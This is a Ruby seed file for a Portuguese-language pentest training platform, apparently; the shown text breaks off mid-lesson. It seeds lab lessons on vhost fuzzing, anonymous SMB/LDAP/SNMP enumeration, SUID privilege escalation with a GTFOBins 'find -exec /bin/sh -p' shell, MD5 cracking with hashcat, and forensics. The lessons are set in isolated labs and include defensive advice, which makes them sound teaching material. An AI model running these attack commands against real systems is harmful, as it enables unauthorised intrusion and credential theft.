# Liga o LabTemplate "Subdomínios e Superfície" (atacante com terminal real + alvo
# HTTP multi-vhost) a aula. Mesmo padrao do recon/dns: garante que a aula existe no
# modulo de reconhecimento (ela e semeada fora do seed principal), mescla as chaves
# do lab no front_matter da versao publicada atual e, se a aula estiver sem conteudo
# (gap em prod), publica uma versao minima ja com o lab. O alvo serve o site publico
# para qualquer Host e esconde admin.acme.local, dev.acme.local e backup.acme.local.
subdom_lab_extras = {
  "lab" => true,
  "objectives" => [
    "Entender o que e um host virtual e como o header Host decide qual site o servidor responde",
    "Estabelecer uma linha de base e reconhecer quando uma resposta destoa dela",
    "Enumerar subdomínios e vhosts escondidos com fuzzing usando ffuf e gobuster",
    "Explorar os hosts internos descobertos para coletar pistas e credenciais expostas",
    "Documentar a superfície de ataque interna como base para as próximas fases do pentest"
  ],
  "checklist" => [
    "Abrir a aba Lab e iniciar o ambiente",
    "No terminal, descobrir a sua rede com ip -o addr e localizar o alvo",
    "Acessar o site público em http://ALVO:8080 e medir o tamanho da resposta padrão",
    "Fuzzar hosts virtuais com a wordlist, filtrando pelo tamanho da linha de base",
    "Confirmar os subdomínios escondidos (admin, dev e backup) com curl -H Host",
    "Ler a credencial exposta no host dev e o arquivo listado no host backup"
  ],
  "hints" => [
    "O alvo está na mesma /24 do seu atacante. Veja seu IP com ip -o addr e identifique o vizinho que responde em 8080.",
    "Um único servidor pode hospedar vários sites: quem decide a resposta é o header Host. Compare curl http://ALVO:8080/ com curl -H 'Host: admin.acme.local' http://ALVO:8080/.",
    "Host desconhecido cai sempre no site público, então meça o tamanho dessa resposta padrão e use-o como filtro: o que destoar é um vhost de verdade.",
    "Com ffuf: ffuf -w /usr/share/wordlists/vhosts.txt -u http://ALVO:8080/ -H 'Host: FUZZ.acme.local' -fs TAMANHO_PADRAO (troque TAMANHO_PADRAO pelo tamanho do site público).",
    "Com gobuster: gobuster vhost -u http://ALVO:8080 --domain acme.local --append-domain -w /usr/share/wordlists/vhosts.txt (ele compara com a linha de base sozinho)."
  ],
  "resources" => [
    { "title" => "OWASP WSTG - Enumerar aplicações no servidor web", "url" => "https://owasp.org/www-project-web-security-testing-guide/" },
    { "title" => "ffuf - Guia de fuzzing (Virtual Host discovery)", "url" => "https://github.com/ffuf/ffuf/wiki" },
    { "title" => "gobuster - Documentação (modo vhost)", "url" => "https://github.com/OJ/gobuster" }
  ]
}

subdom_lesson = Lesson.find_or_create_by!(course_module: mod_recon, slug: "subdominios-superficie") do |l|
  l.title = "Subdomínios e Superfície de Ataque"
  l.access_level = :essential
  l.duration_minutes = 40
  l.xp = 70
  l.status = :published
end

subdom_lesson.update!(lab_type: "Subdomínios e Superfície")
subdom_version = subdom_lesson.lesson_versions.where(status: :published).order(created_at: :desc).first

if subdom_version
  subdom_fm = subdom_version.front_matter || {}
  subdom_version.update!(front_matter: subdom_fm.merge(subdom_lab_extras)) unless subdom_fm["lab"] == true
else
  subdom_body = <<~SUBDOM
    # Subdomínios e superfície de ataque

    A superfície de ataque de uma organização é tudo aquilo que um atacante consegue
    tocar a partir de fora: cada host, cada serviço, cada aplicação exposta. Um único
    servidor web costuma hospedar vários sites ao mesmo tempo, e quem decide qual site
    responder é o header `Host` da requisição. Esses sites são os hosts virtuais, e
    muitos deles, como painéis internos e ambientes de desenvolvimento, nunca deveriam
    estar acessíveis, mas ficam, escondidos apenas pela ausência de um link público.

    Nesta aula você usa o terminal real embutido, uma caixa de ferramentas Linux que
    roda na mesma rede isolada do alvo. Abra a aba **Lab**, inicie o ambiente e espere
    o terminal conectar. O alvo responde em HTTP na porta `8080`.

    ## Descobrindo o alvo

    Antes de tudo, descubra onde você está e quem é o vizinho:

    ```bash
    ip -o addr
    ```

    O alvo está na mesma sub-rede `/24`. Acesse o site público e repare bem no tamanho
    da resposta, ele vai servir de linha de base:

    ```bash
    curl -s -o /dev/null -w "%{size_download}\\n" http://ALVO:8080/
    ```

    Troque `ALVO` pelo IP real que você encontrou.

    ## Como o header Host muda tudo

    O mesmo servidor entrega conteúdo diferente conforme o `Host` pedido. Qualquer host
    desconhecido cai no site público, mas os hosts internos respondem outra coisa:

    ```bash
    curl -s http://ALVO:8080/ -H "Host: naoexiste.acme.local" | head
    curl -s http://ALVO:8080/ -H "Host: admin.acme.local" | head
    ```

    O problema é que você não sabe de antemão os nomes dos hosts internos. É aí que
    entra o fuzzing.

    ## Fuzzing de hosts virtuais

    A ideia é testar uma lista de nomes prováveis no header `Host` e filtrar pela linha
    de base: tudo que responder com tamanho diferente do site público é um vhost real.
    Com o `ffuf`:

    ```bash
    ffuf -w /usr/share/wordlists/vhosts.txt -u http://ALVO:8080/ \\
      -H "Host: FUZZ.acme.local" -fs TAMANHO_PADRAO
    ```

    Troque `TAMANHO_PADRAO` pelo tamanho que você mediu no site público. O `gobuster`
    faz o mesmo e compara com a linha de base sozinho:

    ```bash
    gobuster vhost -u http://ALVO:8080 --domain acme.local --append-domain \\
      -w /usr/share/wordlists/vhosts.txt
    ```

    Os dois devem revelar `admin`, `dev` e `backup`.

    ## Explorando os hosts descobertos

    Cada host interno expõe algo. O painel administrativo está em `admin.acme.local`, o
    ambiente de build em `dev.acme.local` vaza um trecho de `.env` com uma senha fraca,
    e `backup.acme.local` lista um arquivo de backup acessível:

    ```bash
    curl -s http://ALVO:8080/ -H "Host: dev.acme.local"
    curl -s http://ALVO:8080/ -H "Host: backup.acme.local"
    curl -s http://ALVO:8080/db-backup.sql -H "Host: backup.acme.local"
    ```

    ## O que registrar

    Mapear a superfície de ataque vira documentação. Ao final, você deve ter a lista dos
    hosts virtuais descobertos, o que cada um expõe e as credenciais ou arquivos vazados.
    Hosts internos acessíveis a partir de fora são uma falha de configuração real: em
    produção, ambientes de desenvolvimento, painéis e backups nunca devem responder ao
    tráfego externo, e listagem de diretório deve ficar desligada.
  SUBDOM

  subdom_html = Content::MarkdownSanitizer.call(Content::MarkdownParser.call(subdom_body))
  LessonVersion.create!(
    lesson: subdom_lesson,
    content_raw: subdom_body,
    content_html: subdom_html,
    checksum: Digest::SHA256.hexdigest(subdom_body),
    git_sha: "seed-subdominios-superficie-v1",
    front_matter: subdom_lab_extras,
    status: :published
  )
end

# --- Lab real de enumeração SMB/LDAP/SNMP na aula smb-ldap-snmp ---
# Liga o LabTemplate "Enumeração SMB/LDAP/SNMP" (atacante com terminal real + alvo que
# emula serviços corporativos) a aula. Mesmo padrao do recon/dns/subdominios: garante
# que a aula existe no modulo de reconhecimento (ela e semeada fora do seed principal),
# mescla as chaves do lab no front_matter da versao publicada atual e, se a aula estiver
# sem conteudo (gap em prod), publica uma versao minima ja com o lab. O alvo expoe SNMP
# (UDP 1161, community public), LDAP (TCP 1389, bind anonimo) e SMB (TCP 4445, negocia).
smbldap_lab_extras = {
  "lab" => true,
  "objectives" => [
    "Entender por que serviços de rede corporativos (SMB, LDAP e SNMP) mal configurados vazam dados sem exigir credenciais",
    "Enumerar um agente SNMP com a community pública e ler sistema, usuários e processos em execução",
    "Fazer bind anônimo em um diretório LDAP e percorrer a árvore em busca de usuários e segredos",
    "Reconhecer um serviço SMB exposto e entender o risco de uma null session",
    "Documentar os dados sensíveis descobertos como base para as próximas fases do pentest"
  ],
  "checklist" => [
    "Abrir a aba Lab e iniciar o ambiente",
    "No terminal, descobrir a sua rede com ip -o addr e localizar o alvo",
    "Varrer as portas TCP e UDP e identificar os serviços SMB, LDAP e SNMP",
    "Enumerar o SNMP com a community pública e listar sistema, usuários e processos",
    "Fazer bind anônimo no LDAP e percorrer a árvore dc=acme,dc=local",
    "Encontrar o segredo exposto na descrição da conta de serviço no LDAP"
  ],
  "hints" => [
    "O alvo está na mesma /24 do seu atacante. Veja seu IP com ip -o addr e identifique o vizinho. Os serviços estão em portas altas: SMB em 4445/tcp, LDAP em 1389/tcp e SNMP em 1161/udp.",
    "SNMP roda sobre UDP, então o SYN scan padrão não o vê. Use nmap -sU -p 1161 ALVO para confirmá-lo e nmap -p 1389,4445 ALVO para as portas TCP.",
    "O agente SNMP aceita a community pública public na versão 2c. O comando é snmpwalk -v2c -c public ALVO:1161 .1 (a raiz .1 percorre tudo, inclusive processos e a tabela de usuários).",
    "Os usuários ficam na tabela LanManager, no OID .1.3.6.1.4.1.77.1.2.25. Para o LDAP, bind anônimo é -x e a base da árvore é dc=acme,dc=local.",
    "O comando LDAP exato é: ldapsearch -x -H ldap://ALVO:1389 -b \"dc=acme,dc=local\" \"(objectClass=*)\" (troque ALVO pelo IP). Leia a descrição da conta backup_svc. O SMB em smbclient -L //ALVO -p 4445 -N -m SMB2 negocia o dialeto, mas a null session não lista shares neste alvo."
  ],
  "resources" => [
    { "title" => "RFC 3416 - Protocol Operations for SNMPv2", "url" => "https://www.rfc-editor.org/rfc/rfc3416" },
    { "title" => "RFC 4511 - LDAP: The Protocol", "url" => "https://www.rfc-editor.org/rfc/rfc4511" },
    { "title" => "MS-SMB2 - Server Message Block (SMB) Protocol Versions 2 e 3", "url" => "https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-smb2/" },
    { "title" => "OWASP WSTG - Enumerar a infraestrutura e os serviços de rede", "url" => "https://owasp.org/www-project-web-security-testing-guide/" }
  ]
}

smbldap_lesson = Lesson.find_or_create_by!(course_module: mod_recon, slug: "smb-ldap-snmp") do |l|
  l.title = "SMB, LDAP, SNMP e Outros Serviços"
  l.access_level = :essential
  l.duration_minutes = 45
  l.xp = 80
  l.status = :published
end

smbldap_lesson.update!(lab_type: "Enumeração SMB/LDAP/SNMP")
smbldap_version = smbldap_lesson.lesson_versions.where(status: :published).order(created_at: :desc).first

if smbldap_version
  smbldap_fm = smbldap_version.front_matter || {}
  smbldap_version.update!(front_matter: smbldap_fm.merge(smbldap_lab_extras)) unless smbldap_fm["lab"] == true
else
  smbldap_body = <<~SMBLDAP
    # SMB, LDAP, SNMP e outros serviços

    Depois de mapear as portas de um alvo, a próxima pergunta é o que cada serviço
    entrega. Serviços de rede corporativos foram feitos para compartilhar informação
    dentro da organização, e quando ficam mal configurados passam a compartilhá-la
    também com quem não deveria, muitas vezes sem pedir uma única credencial. Nesta aula
    você enumera três clássicos, SNMP, LDAP e SMB, num alvo que simula um servidor de
    arquivos da empresa fictícia ACME.

    Você usa o terminal real embutido, uma caixa de ferramentas Linux que roda na mesma
    rede isolada do alvo. Abra a aba **Lab**, inicie o ambiente e espere o terminal
    conectar. Os serviços estão em portas altas: SMB em `4445/tcp`, LDAP em `1389/tcp` e
    SNMP em `1161/udp`.

    ## Descobrindo o alvo

    Antes de tudo, descubra onde você está e quem é o vizinho:

    ```bash
    ip -o addr
    ```

    O alvo está na mesma sub-rede `/24`. Confirme as portas, lembrando que o SNMP é UDP e
    não aparece no SYN scan padrão:

    ```bash
    nmap -p 1389,4445 ALVO
    nmap -sU -p 1161 ALVO
    ```

    Troque `ALVO` pelo IP real que você encontrou.

    ## Enumerando SNMP

    O SNMP expõe informações de gestão do sistema. Em muitos ambientes a community de
    leitura continua sendo a padrão `public`, o que libera a consulta a qualquer um. Use o
    `snmpwalk` na versão 2c:

    ```bash
    snmpwalk -v2c -c public ALVO:1161 .1
    ```

    A raiz `.1` percorre toda a MIB disponível. Você verá a descrição do sistema, o nome
    do host, o contato e, mais abaixo, os processos em execução. A lista de usuários fica
    na tabela LanManager, que vale consultar diretamente:

    ```bash
    snmpwalk -v2c -c public ALVO:1161 .1.3.6.1.4.1.77.1.2.25
    ```

    Anote os nomes de usuário, eles alimentam ataques de senha nas fases seguintes.

    ## Enumerando LDAP

    O LDAP guarda o diretório da organização, com usuários, grupos e unidades. Um
    diretório bem configurado exige autenticação até para ler, mas este aceita bind
    anônimo, a opção `-x` do `ldapsearch`. Percorra a árvore a partir da base:

    ```bash
    ldapsearch -x -H ldap://ALVO:1389 -b "dc=acme,dc=local" "(objectClass=*)"
    ```

    Você obtém a árvore inteira: a unidade `ou=people`, os usuários com nome, e-mail e
    cargo, e uma conta de serviço. Leia com atenção a descrição da conta `backup_svc`, ela
    guarda um segredo que nunca deveria estar ali. Se quiser descobrir a base sem adivinhar,
    consulte o rootDSE:

    ```bash
    ldapsearch -x -H ldap://ALVO:1389 -s base -b "" namingContexts
    ```

    ## Reconhecendo o SMB

    O SMB é o protocolo de compartilhamento de arquivos. Aqui o alvo mantém a porta aberta
    e negocia o dialeto SMB2, o suficiente para você confirmar o serviço:

    ```bash
    smbclient -L //ALVO -p 4445 -N -m SMB2
    ```

    O cliente negocia o protocolo e então tenta uma null session (sessão sem credenciais).
    Neste alvo a listagem de shares por null session não está disponível, mas o exercício
    mostra o passo que um pentester sempre tenta: em um servidor real mal configurado, essa
    mesma null session revelaria shares como `BACKUP` e a lista de usuários do domínio. Os
    mesmos usuários já apareceram no SNMP e no LDAP, que cobrem a enumeração nesta aula.

    ## O que registrar

    Enumeração bem feita vira documentação. Ao final, você deve ter a descrição do sistema
    e a lista de processos e usuários vindos do SNMP, a árvore do diretório LDAP com os
    usuários e o segredo da conta de serviço, e a confirmação do serviço SMB exposto.
    Community pública, bind anônimo e null session são falhas de configuração reais: em
    produção, troque as communities padrão, exija autenticação no diretório e desative o
    acesso anônimo ao SMB.
  SMBLDAP

  smbldap_html = Content::MarkdownSanitizer.call(Content::MarkdownParser.call(smbldap_body))
  LessonVersion.create!(
    lesson: smbldap_lesson,
    content_raw: smbldap_body,
    content_html: smbldap_html,
    checksum: Digest::SHA256.hexdigest(smbldap_body),
    git_sha: "seed-smb-ldap-snmp-v1",
    front_matter: smbldap_lab_extras,
    status: :published
  )
end

# Liga o LabTemplate "Linux Privilege Escalation" a aula. Lab de exploracao: o terminal
# abre DENTRO do alvo como student (terminal_box=target, shell_user=student) e o
# orquestrador sobe o alvo sem no-new-privileges (allow_privilege_escalation), para o
# SUID escalar. Aula nasce em roadmap_trilhas.rb, por isso o find_or_create_by! garante
# que ela exista num db:seed limpo de producao.
privesc_lab_extras = {
  "lab" => true,
  "objectives" => [
    "Entender o que é o bit SUID e por que ele é perigoso quando mal aplicado",
    "Enumerar binários SUID em um host Linux já comprometido",
    "Diferenciar uid real de uid efetivo (euid) ao escalar privilégio",
    "Explorar um binário SUID para obter um shell com privilégio de root"
  ],
  "checklist" => [
    "Abrir a aba Lab e iniciar o ambiente",
    "No terminal, confirmar sua identidade com id e whoami (você é student, sem privilégio)",
    "Enumerar os binários com bit SUID: find / -perm -4000 -type f 2>/dev/null",
    "Identificar o binário SUID que está sobrando e permite executar comandos",
    "Escalar para root explorando esse binário (padrão GTFOBins)",
    "Ler a flag protegida em /root/flag.txt"
  ],
  "hints" => [
    "Você entrou como student, sem privilégio. Comece confirmando sua identidade com id e olhando o home com ls -la, há uma nota deixada ali.",
    "Binários com o bit SUID rodam com o privilégio do dono do arquivo, não de quem executa. Liste os SUID de root com find / -perm -4000 -type f 2>/dev/null.",
    "Um binário de busca comum está com o SUID sobrando e aceita rodar outros comandos pela opção -exec. Pense em qual é.",
    "O GTFOBins mostra que o find com SUID vira root assim: find . -exec /bin/sh -p \\; -quit (o -p preserva o privilégio efetivo no shell).",
    "Depois de escalar, confirme com id que o euid é 0 (root) e leia o objetivo: cat /root/flag.txt."
  ],
  "resources" => [
    { "title" => "GTFOBins - find", "url" => "https://gtfobins.github.io/gtfobins/find/" },
    { "title" => "HackTricks - Linux Privilege Escalation", "url" => "https://book.hacktricks.xyz/linux-hardening/privilege-escalation" },
    { "title" => "PayloadsAllTheThings - Linux Privilege Escalation", "url" => "https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Linux%20-%20Privilege%20Escalation.md" }
  ]
}

privesc_lesson = Lesson.find_or_create_by!(course_module: mod_infra, slug: "linux-privilege-escalation") do |l|
  l.title = "Linux Privilege Escalation"
  l.access_level = :essential
  l.duration_minutes = 55
  l.xp = 90
  l.status = :published
end

privesc_lesson.update!(lab_type: "Linux Privilege Escalation")
privesc_version = privesc_lesson.lesson_versions.where(status: :published).order(created_at: :desc).first

if privesc_version
  privesc_fm = privesc_version.front_matter || {}
  privesc_version.update!(front_matter: privesc_fm.merge(privesc_lab_extras)) unless privesc_fm["lab"] == true
else
  privesc_body = <<~PRIVESC
    # Linux Privilege Escalation

    Conseguir um shell em um alvo quase nunca é o fim do caminho, é o começo. O primeiro
    acesso costuma cair em uma conta sem privilégio, e o trabalho passa a ser transformar
    esse acesso limitado em controle total da máquina. Nesta aula você entra em um alvo
    Linux como o usuário comum `student` e precisa escalar até `root` explorando um
    binário com o bit SUID mal configurado, um dos vetores mais clássicos de escalonamento
    local.

    O terminal real embutido já abre dentro do próprio alvo, como `student`. Abra a aba
    **Lab**, inicie o ambiente e espere o terminal conectar.

    ## Reconhecendo o terreno

    Antes de qualquer coisa, saiba quem você é e onde está:

    ```bash
    id
    whoami
    ls -la
    ```

    Você é `student`, sem privilégio. Há uma nota deixada no seu home que serve de pista.

    ## O que é o bit SUID

    Um binário com o bit SUID ativado roda com o privilégio do **dono do arquivo**, não de
    quem o executa. Quando o dono é o `root`, qualquer usuário que rode aquele binário
    passa a executá-lo com privilégio de root durante aquela execução. Isso é intencional
    em alguns casos (como o `passwd`), mas vira um furo quando o bit está num binário que
    permite executar comandos arbitrários.

    Liste todos os binários com SUID de root:

    ```bash
    find / -perm -4000 -type f 2>/dev/null
    ```

    ## Explorando o binário vulnerável

    Entre os resultados há um que não deveria estar ali: o `find`. O `find` tem a opção
    `-exec`, que executa um comando para cada resultado, e como ele está rodando com
    privilégio de root, esse comando também roda como root. O GTFOBins documenta o padrão
    exato:

    ```bash
    find . -exec /bin/sh -p \\; -quit
    ```

    A flag `-p` faz o shell preservar o uid **efetivo** (euid) em vez de voltar ao do
    usuário comum. Confirme que escalou:

    ```bash
    id
    ```

    O `euid` agora é `0`, ou seja, root.

    ## Lendo o objetivo

    Com privilégio de root, leia o arquivo que o `student` não podia acessar:

    ```bash
    cat /root/flag.txt
    ```

    ## Como se defende

    O conserto é remover o bit SUID de binários que não precisam dele
    (`chmod u-s /usr/bin/find`), aplicar o princípio do menor privilégio e auditar
    periodicamente os binários SUID do sistema. Monitorar execuções de `find`, `vim` e
    afins com SUID ajuda a detectar abuso.
  PRIVESC

  privesc_html = Content::MarkdownSanitizer.call(Content::MarkdownParser.call(privesc_body))
  LessonVersion.create!(
    lesson: privesc_lesson,
    content_raw: privesc_body,
    content_html: privesc_html,
    checksum: Digest::SHA256.hexdigest(privesc_body),
    git_sha: "seed-linux-privesc-v1",
    front_matter: privesc_lab_extras,
    status: :published
  )
end

# Liga o LabTemplate "Quebra de Hashes - Lab por Sessão" a uma aula NOVA e dedicada.
# Lab de quebra de senhas por sessao (anti-cola): o terminal abre DENTRO do alvo como
# student (terminal_box=target, shell_user=student), o orquestrador sobe o alvo COM
# no-new-privileges (allow_privilege_escalation=false, nada a escalar) e injeta os hashes
# unicos da sessao via LAB_HASHES. A aula tambem e uma room (room_mode via rooms.rake,
# slug quebra-de-senhas) com session_challenge=cracking-md5. A aula nao tem WebLab, entao
# o lab Docker aparece (isRealLab = !isWebLab && lab). A aula e o modulo nascem aqui no
# db:seed (roadmap_trilhas.rb e dev-only, nao roda em producao).
mod_auth_cracking = CourseModule.find_or_create_by!(slug: "autenticacao-sessao") do |m|
  m.title = "Autenticação, Sessão e Controle de Acesso"
  m.position = 5
end

cracking_lab_extras = {
  "lab" => true,
  "objectives" => [
    "Reconhecer o formato usuario:hash e identificar o tipo de hash (MD5 cru)",
    "Montar e rodar um ataque de dicionário com o hashcat e uma wordlist",
    "Recuperar senhas fracas a partir de seus hashes e associá-las a cada usuário",
    "Entender por que MD5 sem salt é inadequado para guardar senhas e quais são as defesas"
  ],
  "checklist" => [
    "Abrir a aba Lab e iniciar o ambiente (os hashes gerados são únicos da sua sessão)",
    "No terminal, confirmar sua identidade com id e ler o seu conjunto de hashes: cat ~/hashes.txt",
    "Rodar o ataque de dicionário: hashcat -m 0 ~/hashes.txt /opt/lab/wordlist.txt",
    "Ver as senhas recuperadas: hashcat -m 0 ~/hashes.txt --show",
    "Submeter a senha de cada usuário nas tarefas da room abaixo"
  ],
  "hints" => [
    "O arquivo ~/hashes.txt tem uma linha por usuário no formato usuario:hash. O hash é um MD5 cru de 32 caracteres hexadecimais.",
    "No hashcat, MD5 cru é o modo 0 (-m 0). O ataque de dicionário usa uma wordlist, que já está em /opt/lab/wordlist.txt.",
    "Comando completo: hashcat -m 0 ~/hashes.txt /opt/lab/wordlist.txt. Se ele disser que já quebrou antes, veja o resultado com --show.",
    "A verificação das tarefas ignora maiúsculas e minúsculas, então responda a senha como o hashcat mostrar, com ou sem acento de caixa."
  ],
  "resources" => [
    { "title" => "hashcat - Wiki oficial", "url" => "https://hashcat.net/wiki/" },
    { "title" => "hashcat - exemplos de modos de hash", "url" => "https://hashcat.net/wiki/doku.php?id=example_hashes" },
    { "title" => "OWASP - Password Storage Cheat Sheet", "url" => "https://cheatsheetseries.owasp.org/cheatsheets/Password_Storage_Cheat_Sheet.html" }
  ]
}

cracking_lesson = Lesson.find_or_create_by!(course_module: mod_auth_cracking, slug: "quebra-de-senhas") do |l|
  l.title = "Quebra de Senhas e Hashes"
  l.access_level = :essential
  l.duration_minutes = 45
  l.xp = 80
  l.status = :published
end

cracking_lesson.update!(lab_type: "Quebra de Hashes - Lab por Sessão")
cracking_version = cracking_lesson.lesson_versions.where(status: :published).order(created_at: :desc).first

if cracking_version
  cracking_fm = cracking_version.front_matter || {}
  cracking_version.update!(front_matter: cracking_fm.merge(cracking_lab_extras)) unless cracking_fm["lab"] == true
else
  cracking_body = <<~CRACKING
    # Quebra de Senhas e Hashes

    Quando uma aplicação guarda senhas, ela nunca deveria guardar o texto claro. O certo é
    guardar um **hash** da senha, um resumo de tamanho fixo e de mão única, de onde não se
    volta para a senha original por cálculo direto. O problema é que, se o hash for fraco
    (como MD5 sem sal) e a senha for comum, um atacante que vaze o banco consegue recuperar
    a senha testando candidatos até achar um cujo hash bata. É isso que você pratica aqui,
    com hashes únicos da sua sessão.

    Abra a aba **Lab**, inicie o ambiente e espere o terminal conectar. Você entra como o
    usuário `student`, e os hashes do seu laboratório são gerados só para a sua sessão.

    ## Lendo o seu conjunto de hashes

    Cada aluno recebe um conjunto diferente. Veja o seu:

    ```bash
    id
    cat ~/hashes.txt
    ```

    Cada linha está no formato `usuario:hash`. O hash é um MD5 cru, 32 caracteres
    hexadecimais. MD5 é rápido de calcular, e é exatamente por isso que é péssimo para
    guardar senhas, um atacante calcula bilhões de candidatos por segundo.

    ## Ataque de dicionário com o hashcat

    Em vez de testar todas as combinações possíveis (força bruta), o ataque de dicionário
    testa apenas uma lista de palavras prováveis, a **wordlist**. A do laboratório já está
    em `/opt/lab/wordlist.txt`. Rode o hashcat no modo de MD5 cru (`-m 0`):

    ```bash
    hashcat -m 0 ~/hashes.txt /opt/lab/wordlist.txt
    ```

    Quando terminar, veja as senhas recuperadas:

    ```bash
    hashcat -m 0 ~/hashes.txt --show
    ```

    A saída mostra cada `hash:senha` que o hashcat quebrou. Associe cada senha ao usuário
    correspondente pela linha do `~/hashes.txt`.

    ## Respondendo a room

    Logo abaixo desta aula há uma room com uma tarefa por usuário (ana, beto, carla e os
    demais). Para cada um, informe a senha em texto claro que você recuperou. Como os hashes
    são únicos da sua sessão, não adianta copiar a resposta de outra pessoa, o gabarito do
    colega não bate com os seus hashes. A verificação ignora maiúsculas e minúsculas.

    ## Como se defende

    Guardar senha com hash rápido e sem sal é o erro central aqui. As defesas são:

    - Usar uma função de derivação de chave **lenta e com sal** por senha, como **bcrypt**,
      **scrypt** ou **Argon2**, em vez de MD5 ou SHA simples. O sal impede tabelas pré
      calculadas (rainbow tables) e o custo alto torna o ataque de dicionário caro.
    - Exigir senhas longas e bloquear as mais comuns, o que derruba a eficácia da wordlist.
    - Limitar tentativas de login e monitorar vazamentos, para reduzir o valor de um banco
      roubado.

    A lição prática: a mesma técnica que te deixou recuperar essas senhas fracas é inútil
    contra uma senha longa guardada com Argon2 e sal.
  CRACKING

  cracking_html = Content::MarkdownSanitizer.call(Content::MarkdownParser.call(cracking_body))
  LessonVersion.create!(
    lesson: cracking_lesson,
    content_raw: cracking_body,
    content_html: cracking_html,
    checksum: Digest::SHA256.hexdigest(cracking_body),
    git_sha: "seed-quebra-de-senhas-v1",
    front_matter: cracking_lab_extras,
    status: :published
  )
end

# Coloca a aula nova nas trilhas que incluem o modulo de autenticacao, como item
# OPCIONAL (required:false) para nao invalidar a conclusao de quem ja terminou a trilha.
# Idempotente via find_or_create_by!. roadmap_trilhas.rb (dev) tambem a inclui num
# bootstrap limpo; aqui garante a presenca em producao, onde aquele script nao roda.
[%w[do-zero-ao-pentest], %w[seguranca-ofensiva-essencial]].each do |(path_slug)|
  path = LearningPath.find_by(slug: path_slug)
  next unless path

  unless PathItem.exists?(learning_path: path, lesson: cracking_lesson)
    next_position = (PathItem.where(learning_path: path).maximum(:position) || 0) + 1
    PathItem.create!(learning_path: path, lesson: cracking_lesson, position: next_position, required: false)
  end
end

# Liga o LabTemplate "Forense - Evidências e Cadeia de Custódia" a aula. Lab de análise
# (não de exploração): o terminal abre DENTRO da estação como analyst (terminal_box=target,
# shell_user=analyst) e o orquestrador sobe o alvo COM no-new-privileges, pois não se
# escala nada (allow_privilege_escalation=false). A aula nasce em roadmap_trilhas.rb, por
# isso o find_or_create_by! garante que ela exista num db:seed limpo de produção.
forense_lab_extras = {
  "lab" => true,
  "objectives" => [
    "Preservar a cadeia de custódia calculando e registrando hashes SHA256 das evidências antes de qualquer análise",
    "Extrair credenciais que trafegam em texto claro de uma captura de rede com o tshark",
    "Ler os metadados EXIF de uma imagem e identificar dados ocultos anexados ao arquivo",
    "Identificar o tipo real de um arquivo pelos seus magic bytes com o file e inspecionar um banco SQLite",
    "Correlacionar evidências de fontes distintas para atribuir responsabilidade em um incidente"
  ],
  "checklist" => [
    "Abrir a aba Lab, iniciar o ambiente e, no terminal, confirmar sua identidade com id e whoami (você é analyst) e localizar as evidências em ~/evidencias",
    "Preservar a cadeia de custódia: conferir o manifesto com sha256sum -c e registrar os seus próprios hashes das evidências ANTES de analisar",
    "Analisar a captura.pcap com o tshark e extrair a credencial (usuário e senha) que trafega em texto claro",
    "Ler os metadados EXIF da foto com o exiftool (autor, data, câmera e comentário)",
    "Procurar dados ocultos na imagem com strings e binwalk (conteúdo anexado após o fim do JPEG)",
    "Identificar o arquivo suspeito com o file, abrir o banco SQLite com o sqlite3 e cruzar as pistas para confirmar o responsável"
  ],
  "hints" => [
    "As evidências estão em ~/evidencias e o caso começa em ~/LEIA-ME-CASO.txt. Antes de tocar em qualquer arquivo, a cadeia de custódia exige registrar o hash de cada um, veja os arquivos com ls -la ~/evidencias.",
    "Cadeia de custódia: confira a integridade das evidências com sha256sum -c ~/MANIFESTO-CADEIA-CUSTODIA.sha256 e registre os seus próprios com sha256sum ~/evidencias/* | tee ~/evidencias/meus_hashes.txt, só então comece a analisar.",
    "A captura tem um login FTP em texto claro, siga os comandos do protocolo: tshark -r ~/evidencias/captura.pcap -Y ftp.request -T fields -e ftp.request.command -e ftp.request.arg e procure as linhas USER e PASS (ou use -z follow,tcp,ascii,0 -q).",
    "Metadados: exiftool ~/evidencias/foto_suspeito.jpg revela o Artist, a data e um User Comment. Para o dado oculto, veja o fim do arquivo com strings ~/evidencias/foto_suspeito.jpg | tail ou binwalk ~/evidencias/foto_suspeito.jpg.",
    "Arquivo suspeito: file ~/evidencias/dump.bin mostra que é um banco SQLite, abra com sqlite3 ~/evidencias/dump.bin e rode .tables e SELECT * FROM funcionarios; e SELECT * FROM acessos;, depois cruze o nome do EXIF, o usuário do FTP e os registros do banco para confirmar o responsável."
  ],
  "resources" => [
    { "title" => "NIST SP 800-86 - Guide to Integrating Forensic Techniques into Incident Response", "url" => "https://csrc.nist.gov/publications/detail/sp/800-86/final" },
    { "title" => "Wireshark User's Guide", "url" => "https://www.wireshark.org/docs/wsug_html_chunked/" },
    { "title" => "tshark - Manual Page", "url" => "https://www.wireshark.org/docs/man-pages/tshark.html" },
    { "title" => "ExifTool by Phil Harvey", "url" => "https://exiftool.org/" }
  ]
}

forense_lesson = Lesson.find_or_create_by!(course_module: mod_post, slug: "evidencias-cadeia-custodia") do |l|
  l.title = "Evidências e Cadeia de Custódia"
  l.access_level = :essential
  l.duration_minutes = 35
  l.xp = 60
  l.status = :published
end

forense_lesson.update!(lab_type: "Forense - Evidências e Cadeia de Custódia")
forense_version = forense_lesson.lesson_versions.where(status: :published).order(created_at: :desc).first

if forense_version
  forense_fm = forense_version.front_matter || {}
  forense_version.update!(front_matter: forense_fm.merge(forense_lab_extras)) unless forense_fm["lab"] == true
else
  forense_body = <<~FORENSE
    # Evidências e Cadeia de Custódia

    Em uma investigação de incidente, a forma como você coleta e manuseia as evidências
    importa tanto quanto o que elas revelam. Uma evidência manuseada sem cuidado perde
    valor, por isso o primeiro passo de qualquer análise é preservar a cadeia de custódia,
    ou seja, registrar quem teve acesso a cada artefato, quando, e provar que ele não foi
    alterado desde a coleta. A ferramenta básica para isso é o hash criptográfico.

    Nesta aula você entra em uma estação de análise forense como o usuário `analyst` e
    examina os artefatos de um caso de suspeita de exfiltração de dados. O terminal real
    embutido já abre dentro da própria estação. Abra a aba **Lab**, inicie o ambiente e
    espere o terminal conectar, depois comece lendo `~/LEIA-ME-CASO.txt`.

    ## Preservando a cadeia de custódia

    Antes de abrir qualquer evidência, calcule e registre o hash de cada uma. Assim você
    prova que analisou exatamente o que foi coletado:

    ```bash
    sha256sum -c ~/MANIFESTO-CADEIA-CUSTODIA.sha256
    sha256sum ~/evidencias/* | tee ~/evidencias/meus_hashes.txt
    ```

    O `-c` confere os hashes oficiais do manifesto. Só depois de confirmar a integridade
